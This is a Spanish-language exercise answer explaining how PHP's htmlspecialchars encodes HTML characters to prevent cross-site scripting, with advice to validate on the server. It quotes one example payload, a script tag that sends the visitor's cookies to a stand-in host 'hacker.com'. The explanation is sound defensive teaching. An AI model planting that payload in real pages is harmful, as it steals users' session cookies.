# Respuestas - Ejercicio 2.1

## ¿Por qué sanitizamos con `htmlspecialchars`? ¿Qué tipo de ataque previene?

`htmlspecialchars()` convierte caracteres especiales de HTML como `<`, `>`, `"`, `'` y `&`
en sus entidades equivalentes (`&lt;`, `&gt;`, `&quot;`, etc.), de modo que el navegador
los muestre como texto plano en lugar de interpretarlos como código HTML o JavaScript.

### Ataque que previene: XSS (Cross-Site Scripting)

El XSS ocurre cuando un usuario malicioso introduce código JavaScript en un campo
de formulario, y ese código se ejecuta en el navegador de otras personas que ven
ese contenido después.

**Ejemplo de ataque sin sanitizar:**

Si alguien escribe esto en el campo "mensaje":

```
<script>document.location='http://hacker.com?cookie='+document.cookie</script>
```

Sin `htmlspecialchars`, ese script se ejecutaría en el navegador de cualquier
administrador que abra la bandeja de mensajes. Podría:
- Robar cookies de sesión
- Redirigir a sitios falsos (phishing)
- Modificar el contenido visible de la página

**Con `htmlspecialchars`**, ese texto se convierte en:

```
&lt;script&gt;document.location=...&lt;/script&gt;
```

Y se muestra como texto inofensivo, nunca se ejecuta.

### Regla de oro del backend

> Nunca confíes en datos que vienen del usuario.
> Siempre sanitiza antes de mostrar cualquier dato en el HTML.

Las validaciones HTML5 (`required`, `type="email"`) son solo una conveniencia visual
para el usuario — cualquier persona puede saltárselas usando herramientas como Postman
o curl. La validación y sanitización **siempre** debe hacerse en el servidor.
